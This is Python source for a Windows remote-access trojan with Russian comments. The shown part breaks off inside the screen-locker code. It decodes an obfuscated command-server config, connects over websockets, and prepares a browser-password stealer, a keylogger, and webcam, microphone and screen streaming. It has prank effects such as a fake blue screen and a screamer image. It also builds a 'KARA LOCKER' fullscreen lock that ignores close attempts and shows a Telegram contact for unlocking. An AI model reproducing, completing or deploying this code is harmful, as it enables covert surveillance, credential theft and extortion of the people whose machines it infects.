import sys, os, time, json, socket, threading, asyncio, ssl, base64, subprocess, ctypes, webbrowser, collections, tempfile
import platform, getpass, shutil, re, random, io
from concurrent.futures import ThreadPoolExecutor

# --- БИБЛИОТЕКИ ---
try: import winreg
except ImportError: winreg = None
try: import websockets
except ImportError: sys.exit(1)
try: import cv2
except ImportError: cv2 = None
try: import numpy as np
except ImportError: np = None
try: import sounddevice as sd
except ImportError: sd = None
try: import psutil
except ImportError: psutil = None
try: import tkinter as tk
except ImportError: HAVE_TK = False
else: HAVE_TK = True

# Стиллер
try: import sqlite3
except ImportError: pass
try: import win32crypt
except ImportError: win32crypt = None

# Кейлоггер
try: import keyboard
except ImportError: keyboard = None

# Звук и картинки
try: import pygame
except ImportError: pygame = None
try: import winsound
except ImportError: winsound = None
try: 
    from PIL import Image, ImageTk
    HAVE_PIL = True
except ImportError: 
    HAVE_PIL = False

EXECUTOR = ThreadPoolExecutor(max_workers=10)

# --- НАСТРОЙКИ БИЛДА ---
CFG_B64 = "CFG_B64"
CFG_KEY = "CFG_KEY"

def get_config():
    try:
        decoded = base64.b64decode(CFG_B64.encode()).decode()
        result = "".join(chr(ord(ch) ^ ord(CFG_KEY[i % len(CFG_KEY)])) for i, ch in enumerate(decoded))
        return json.loads(result)
    except: return None

cfg = get_config()
if not cfg: sys.exit(1)

SERVER_WS = cfg.get("server", "").strip().rstrip("/")
CLIENT_TOKEN = cfg.get("token", "")
CLIENT_ID = cfg.get("client_id", socket.gethostname().replace(" ", "_").lower())

ws_conn = None
loop = None
_stream_state = {"running": False, "fps": 15, "quality": 50, "maxw": 800}
_mic_running = False
_cam_running = False
_locker_window = None
_audio_buffer = collections.deque()
_kl_running = False
_sound_state = True
_admin_mode = True

SCREAMER_IMG_B64 = "data:image/jpeg;base64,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"

def send_ws_json(payload):
    if ws_conn and loop and loop.is_running():
        try: asyncio.run_coroutine_threadsafe(ws_conn.send(json.dumps(payload)), loop)
        except: pass

def send_ws_bin(payload):
    if ws_conn and loop and loop.is_running():
        try: asyncio.run_coroutine_threadsafe(ws_conn.send(payload), loop)
        except: pass

# ---- РЕАЛЬНЫЕ ЭФФЕКТЫ (WinAPI) ----
def effect_shake(duration=5):
    try:
        def _shake():
            hwnds = []
            def enum_windows(hwnd, lParam):
                if ctypes.windll.user32.IsWindowVisible(hwnd):
                    hwnds.append(hwnd)
                return True
            ctypes.windll.user32.EnumWindows(ctypes.WINFUNCTYPE(ctypes.c_bool, ctypes.c_int, ctypes.c_int)(enum_windows), 0)
            
            end_time = time.time() + int(duration)
            while time.time() < end_time:
                for hwnd in hwnds:
                    rect = ctypes.wintypes.RECT()
                    ctypes.windll.user32.GetWindowRect(hwnd, ctypes.byref(rect))
                    x = rect.left + random.randint(-20, 20)
                    y = rect.top + random.randint(-20, 20)
                    ctypes.windll.user32.MoveWindow(hwnd, x, y, rect.right - rect.left, rect.bottom - rect.top, True)
                time.sleep(0.05)
        threading.Thread(target=_shake, daemon=True).start()
    except: pass

def effect_invert(duration=5):
    try:
        hdc = ctypes.windll.user32.GetDC(0)
        rop = ctypes.windll.gdi32.SetROP2(hdc, 6)
        ctypes.windll.gdi32.Rectangle(hdc, 0, 0, 1920, 1080)
        time.sleep(int(duration))
        ctypes.windll.user32.ReleaseDC(0, hdc)
    except: pass

def effect_monitor_off(duration=5):
    try:
        ctypes.windll.user32.SendMessageW(0xFFFF, 0x0112, 0xF170, 2)
        time.sleep(int(duration))
        ctypes.windll.user32.SendMessageW(0xFFFF, 0x0112, 0xF170, -1)
    except: pass

def effect_bsod(duration=5):
    if not HAVE_TK: return
    def _show():
        root = tk.Tk()
        root.attributes("-fullscreen", True)
        root.attributes("-topmost", True)
        root.configure(bg="#0078D7")
        frame = tk.Frame(root, bg="#0078D7")
        frame.pack(expand=True)
        
        tk.Label(frame, text=":(", font=("Segoe UI", 100, "bold"), fg="white", bg="#0078D7").pack(pady=(50, 20))
        tk.Label(frame, text="Твой ПК столкнулся с проблемой и будет перезагружен.", font=("Segoe UI", 24), fg="white", bg="#0078D7", wraplength=800).pack(pady=10)
        tk.Label(frame, text="Сбор данных об ошибке...", font=("Segoe UI", 16), fg="white", bg="#0078D7").pack(pady=20)
        tk.Label(frame, text="0% завершено", font=("Segoe UI", 14), fg="white", bg="#0078D7").pack()
        
        root.after(int(duration) * 1000, root.destroy)
        root.mainloop()
    threading.Thread(target=_show, daemon=True).start()

# ---- СКРИМЕР ----
def run_screamer():
    if not HAVE_TK: return
    def _show():
        root = tk.Tk()
        root.attributes("-fullscreen", True)
        root.attributes("-topmost", True)
        root.configure(bg="black")
        
        try:
            if winsound:
                winsound.Beep(2500, 1000)
        except: pass
        
        try:
            if HAVE_PIL:
                b64_data = SCREAMER_IMG_B64.split(",")[1]
                img_data = base64.b64decode(b64_data)
                img = Image.open(io.BytesIO(img_data))
                img = img.resize((root.winfo_screenwidth(), root.winfo_screenheight()), Image.Resampling.LANCZOS)
                photo = ImageTk.PhotoImage(img)
                lbl = tk.Label(root, image=photo, bg="black")
                lbl.image = photo 
                lbl.pack(expand=True)
            else:
                tk.Label(root, text="БУ!", fg="white", bg="black", font=("Arial", 200, "bold")).pack(expand=True)
        except Exception as e:
            tk.Label(root, text="БУ!", fg="white", bg="black", font=("Arial", 200, "bold")).pack(expand=True)

        root.after(3000, root.destroy)
        root.mainloop()
    threading.Thread(target=_show, daemon=True).start()

# ---- ВИНЛОКЕР ----
REAPER_ASCII = """
           ;::::;
           ;::::; :;
         ;:::::'   :;
        ;:::::;     ;.
       ,:::::'       ;           OOO\\
       ::::::;       ;          OOOOO\\
       ;:::::;       ;         OOOOOOOO
      ,;::::::;     ;'         / OOOOOOO
    ;:::::::::`. ,,,;.        /  / DOOOOOO
  .';:::::::::::::::::;,     /  /     DOOOO
,::::::;::::::;;;;::::;,   /  /        DOOO
;`::::::`'::::::;;;::::: ,#/  /          DOOO
:`:::::::`;::::::;;::: ;::#  /            DOOO
::`:::::::`;:::::::: ;::::# /              DOO
`:`:::::::`;:::::: ;::::::#/               DOO
:::`:::::::`;; ;:::::::::##                OO
::::`:::::::`;::::::::;:::#                OO
`:::::`::::::::::::;'`:;::#                O
  `:::::`::::::::;' /  / `:#
   ::::::`:::::;'  /  /   `#
"""

def run_locker(password, text, tg_contact):
    global _locker_window
    if not HAVE_TK: return
    if _locker_window and _locker_window.winfo_exists(): 
        _locker_window.deiconify() 
        return
        
    unlocked_flag = [False]
    
    _locker_window = tk.Tk()
    _locker_window.title("KARA LOCKER")
    _locker_window.configure(background="#000000")
    _locker_window.attributes("-fullscreen", True)
    _locker_window.attributes('-topmost', 1)
    
    def on_closing(event=None):
        _locker_window.attributes("-fullscreen", True)
        _locker_window.attributes('-topmost', 1)
        _locker_window.update()
        return "break"
        
    _locker_window.protocol("WM_DELETE_WINDOW", on_closing)
    _locker_window.bind('<Alt-F4>', on_closing)

    container = tk.Frame(_locker_window, bg='#000000')
    container.place(relx=0.5, rely=0.5, anchor='center')

    header = tk.Label(container, text="!!! ВНИМАНИЕ !!!", font=("Impact", 40, "bold"), fg="red", bg="#000000")
    header.pack(fill=tk.X, pady=(0, 20))

    reaper_label = tk.Label(container, text="", font=("Consolas", 14, "bold"), fg="#ffffff", bg="#000000", justify="left", anchor="w")
    reaper_label.pack(pady=(0, 20))

    text_container = tk.Frame(container, bg='#000000')
    
    main_text_label = tk.Label(text_container, text=text, font=("Consolas", 14, "bold"), fg="#ff3333", bg="#000000", justify="left", anchor="w")
    main_text_label.pack(pady=(0, 20))

    input_frame = tk.Frame(text_container, bg='#000000', highlightbackground="red", highlightthickness=2)
    entry = tk.Entry(input_frame, font=("Consolas", 18, "bold"), width=30, justify='center', bg='#0a0a0a', fg='#ff0000', insertbackground='#ff0000', relief='flat', bd=10)
    entry.pack()
    input_frame.pack(pady=(0, 20))

    bottom_label = tk.Label(container, text=f"Контакт: {tg_contact}", fg='#777777', bg='#000000', font=("Consolas", 14, "bold"))
    bottom_label.pack(side='bottom', pady=20)

    reaper_lines = REAPER_ASCII.strip().split('\n')
    current_line = [0]

    def animate_reaper_typing():
        if unlocked_flag[0]: return
        if current_line[0] < len(reaper_lines):
            current_text = "\n".join(reaper_lines[:current_line[0] + 1])
            reaper_label.config(text=current_text)
            current_line[0] += 1
            reaper_label.config(fg=random.choice(["#ffffff", "#ff0000", "#aaaaaa"]))
            _locker_window.after(50, animate_reaper_typing)
        else:
            pulse_reaper()

    def pulse_reaper():
        if unlocked_flag[0] or not reaper_label.winfo_ismapped(): return
        colors = ["#ffffff", "#ff0000", "#dddddd", "#ff0000"]
        idx = getattr(pulse_reaper, 'idx', 0)
        reaper_label.config(fg=colors[idx])
        pulse_reaper.idx = (idx + 1) % len(colors)
        _locker_window.after(150, pulse_reaper)

    def switch_to_text():
        if unlocked_flag[0]: return
        reaper_label.pack_forget()
        text_container.pack()
        entry.focus_force()

    _locker_window.after(300, animate_reaper_typing)
    _locker_window.after(5000, switch_to_text)

    def check_password(event=None):
        if entry.get().strip() == password:
            unlocked_flag[0] = True
            unlock_system()
        else:
            entry.delete(0, tk.END)
            input_frame.config(highlightbackground="darkred")
            _locker_window.after(300, lambda: input_frame.config(highlightbackground="red"))

    entry.bind('<Return>', check_password)
    _locker_window.bind('<Return>', check_password)

    def loop_block():
        if not keyboard: return
